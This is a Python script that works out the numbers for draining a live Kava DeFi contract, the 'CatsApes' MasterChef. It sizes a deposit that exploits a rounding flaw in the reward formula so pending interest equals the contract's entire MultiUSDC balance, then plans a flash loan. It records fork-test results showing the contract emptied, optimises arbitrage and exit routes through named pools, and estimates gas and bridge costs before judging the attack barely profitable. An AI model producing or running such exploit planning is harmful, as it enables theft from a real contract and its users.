#!/usr/bin/env python3
"""EX-304 CatsApes Kava reproducible arithmetic from fresh pinned state (block 24178219, ts 1798597600)."""
import json, math

OUT = {}

# --- Fresh chain/pin facts (from kava_state_pin_24178219.json) ---
PIN = 24178219
TS = 1798597600
B_USDC_UNITS = 95183183          # MultiUSDC balance of MasterChef at pin
B_DAI_UNITS = 1008632007521851693
B_USDT_UNITS = 1552397
HARVEST_INTERVAL = 2678400       # 31 days
INTEREST_RATE = 8
PER_DAY = (INTEREST_RATE * 1000) // 365  # 21

# --- Exploit threshold ---
# pending = floor(31 * 21 * (A+1) / 100000) = floor(651*(A+1)/100000)
need_A_plus_1 = math.ceil(B_USDC_UNITS * 100000 / 651)
A = need_A_plus_1 - 1
pending = (31 * PER_DAY * (A + 1)) // 100000
assert pending == B_USDC_UNITS
FLASH_FEE_UNITS = math.ceil(A * 3 / 1000)  # Equilibre V2 0.3%
net_units_flash = B_USDC_UNITS - FLASH_FEE_UNITS  # gain over 1-unit seed (borrower ends with B+1-fee, started with 1)
borrower_final_units = B_USDC_UNITS + 1 - FLASH_FEE_UNITS

OUT["exploit"] = {
    "pin_block": PIN, "pin_timestamp": TS,
    "masterchef_multiusdc_units": B_USDC_UNITS,
    "masterchef_multidai_units": str(B_DAI_UNITS),
    "masterchef_multiusdt_units": B_USDT_UNITS,
    "harvest_interval_seconds": HARVEST_INTERVAL,
    "interest_rate": INTEREST_RATE, "per_day_interest_integer": PER_DAY,
    "seed_units": 1,
    "deposit_A_units": A,
    "pending_units": pending,
    "flash_fee_units_0p3pct": FLASH_FEE_UNITS,
    "borrower_gain_over_seed_units": net_units_flash,
    "borrower_final_balance_units": borrower_final_units,
    "fork_test_result": {
        "exploit_no_flash_profit_units": 95183183,
        "exploit_flash_borrower_final_units": 51319966,
        "pair_before_units": 16422809270,
        "pair_after_units": 16462273008,
        "masterchef_after_units": 0,
    },
    "maturity_date_from_pin_plus_31d": "2027-01-30T02:26:40Z",
}

# --- Exit liquidity / depeg valuation ---
# Real external prices from downstream pools at pin 24178003 (kava_pools_state_pin_24178003.json)
USDTG_USDT = 9638.921687
LION_IN_USDT_POOL = 1156643.3344689115
LION_PRICE_USD = USDTG_USDT / LION_IN_USDT_POOL
LINE_IN_USDT_POOL = 205.1658645944764
LINE_USDT = 923.898549
LINE_PRICE_USD = LINE_USDT / LINE_IN_USDT_POOL
TIGER_POOL_TIGER = 422714.92524300337
TIGER_POOL_LION = 238974574.5353772
TIGER_PRICE_USD = (TIGER_POOL_LION / TIGER_POOL_TIGER) * LION_PRICE_USD
WKAVA_PRICE_USD = 0.02685459  # CoinGecko KAVA; on-chain genuine USDt/WKAVA ~0.02688

exit_pools = {
    "USDC/WKAVA surf 0x6bBE": (3090.717603, 2135.193422029646 * WKAVA_PRICE_USD),
    "USDC/WKAVA eq 0x5C27": (1242.251033, 858.4775255621516 * WKAVA_PRICE_USD),
    "USDC/WKAVA elk 0x3E22": (250.355971, 173.10498848289598 * WKAVA_PRICE_USD),
    "USDC/WKAVA photon 0x9741": (64.661319, 44.72672748048822 * WKAVA_PRICE_USD),
    "USDC/LION elk 0x59e3": (3256.809656, 7202.983140796912 * LION_PRICE_USD),
    "USDC/LION eq 0x09d6": (7904.737915, 17471.306382976416 * LION_PRICE_USD),
    "USDC/LINE eq 0x8f92": (3496.918282, 14.438833987905706 * LINE_PRICE_USD),
    "USDC/TIGER eq 0x7F8e": (3974.495397, 15.44289681722793 * TIGER_PRICE_USD),
    "USDC/axlUSDC eq 0x7a08": (16422.80927, 112.064951),  # axlUSDC ~$1
}
implied = {k: v[1] / v[0] for k, v in exit_pools.items()}
max_implied = max(implied.values())

# DAI/USDC pool arbitrage amplifies MultiUSDC token count
U1, D1 = 159.453579, 6681.013084884695       # USDC/DAI eq 0x9aCA
U2, D2 = 197.63794, 2772.125176298387        # USDC/DAI eq 0xF7Be
f = 0.997
def arb(x):
    dout = D1 * (f * x) / (U1 + f * x)
    uout = U2 * (f * dout) / (D2 + f * dout)
    return uout - x, dout, uout

def optimize_arb(amount):
    lo, hi = 0.0, amount
    for _ in range(200):
        m1 = lo + (hi - lo) / 3
        m2 = hi - (hi - lo) / 3
        if arb(m1)[0] < arb(m2)[0]:
            lo = m1
        else:
            hi = m2
    x = (lo + hi) / 2
    p, dout, uout = arb(x)
    return x, p, dout, uout

x_flash, p_flash, d_flash, u_flash = optimize_arb(net_units_flash / 1e6)
final_flash_usdc = net_units_flash / 1e6 - x_flash + u_flash
gross_flash_upper = final_flash_usdc * max_implied

# Self-funded upper bound (if 14,621.072657 MultiUSDC already held for free; no flash fee)
x_full, p_full, d_full, u_full = optimize_arb(B_USDC_UNITS / 1e6)
final_full_usdc = B_USDC_UNITS / 1e6 - x_full + u_full
gross_full_upper = final_full_usdc * max_implied

# Concrete WKAVA-only route for flash path (4 main pools, constant product 0.3% fee, split optimized)
wk = [(3090.717603, 2135.193422029646), (1242.251033, 858.4775255621516),
      (250.355971, 173.10498848289598), (64.661319, 44.72672748048822)]
xs = [final_flash_usdc / len(wk)] * len(wk)
for _ in range(5000):
    margins = [w * f * u / (u + f * xi) ** 2 for (u, w), xi in zip(wk, xs)]
    imax = max(range(len(wk)), key=lambda i: margins[i])
    imin = min(range(len(wk)), key=lambda i: margins[i])
    if margins[imax] - margins[imin] < 1e-13:
        break
    step = min(0.001, xs[imin])
    xs[imin] -= step
    xs[imax] += step
wk_out = sum(w * f * xi / (u + f * xi) for (u, w), xi in zip(wk, xs))
wk_value = wk_out * WKAVA_PRICE_USD

OUT["exit_liquidity"] = {
    "usd_prices": {"WKAVA": WKAVA_PRICE_USD, "LION": LION_PRICE_USD, "LINE": LINE_PRICE_USD, "TIGER": TIGER_PRICE_USD},
    "implied_usd_per_multiusdc_by_pool": implied,
    "max_implied_usd_per_multiusdc": max_implied,
    "multiusdc_depeg": "Multichain-bridged USDC (owner=Multichain router 0x639A...2c5C; Multichain ceased operations Jul 2023); DEX price ~$0.0185 vs $1",
    "multidai_implied_usd": 0.00132,
    "multiusdt_implied_usd": 0.00150,
    "usdc_dai_pool_arb": {
        "pool1_USDC_DAI_0x9aCA": [U1, D1], "pool2_USDC_DAI_0xF7Be": [U2, D2],
        "optimal_input_flash_path_usdc": x_flash, "profit_usdc": p_flash,
        "flash_path_final_multiusdc": final_flash_usdc,
        "full_drain_optimal_input_usdc": x_full, "profit_full_usdc": p_full,
        "full_drain_final_multiusdc": final_full_usdc,
    },
    "flash_path_gross_realizable_upper_usd": gross_flash_upper,
    "flash_path_wkava_route_concrete_usd": wk_value,
    "flash_path_wkava_out": wk_out,
    "self_funded_upper_bound_usd": gross_full_upper,
    "verified_canonical_pool_extraction_note": "All pools imply ~$0.0184-0.0186 per MultiUSDC; axlUSDC pool implies $0.00682; DAI/USDT pools are circular between depegged assets. Upper bound uses max independently-valued implied price, ignoring slippage/fees, so actual proceeds are lower.",
}

# --- Gas & capital ---
OUT["costs"] = {
    "kava_gas_price_wei": 1000000000,
    "estimated_seed_tx_gas": 120000,
    "estimated_harvest_tx_gas": 900000,
    "kava_price_usd": 0.02685459,
    "gas_usd_est": (120000 + 900000) * 1e9 / 1e18 * 0.02685459,
    "min_onchain_capital_usd": 0.0001,  # seed dust + gas; flash principal borrowed
    "bridge_note": "Axelar Satellite/Squid (axlUSDC) or Stargate inbound to Kava; exact live Kava bridge quote UNVERIFIED (no public keyless API access). Gross realizable < $2.23 < $5 before any bridge fee, so NO-GO does not depend on bridge cost.",
    "live_bridge_quote_status": "UNVERIFIED - LiFi does not list Kava; Relayed/Squid API key required",
}

# --- Final verdict numbers ---
OUT["verdict_numbers"] = {
    "nominal_max_units_usdc": B_USDC_UNITS,
    "nominal_face_value_usd_wrong": round(B_USDC_UNITS / 1e6 * 0.999749, 6),
    "flash_path_max_realizable_pre_bridge_usd": round(gross_flash_upper, 4),
    "self_funded_upper_bound_pre_bridge_usd": round(gross_full_upper, 4),
    "dossier_claimed_profit_usd": 95.176199,
    "reported_expected_profit_now_usd": 1.41,
    "reported_max_profit_usd": 2.23,
}

print(json.dumps(OUT, indent=1))
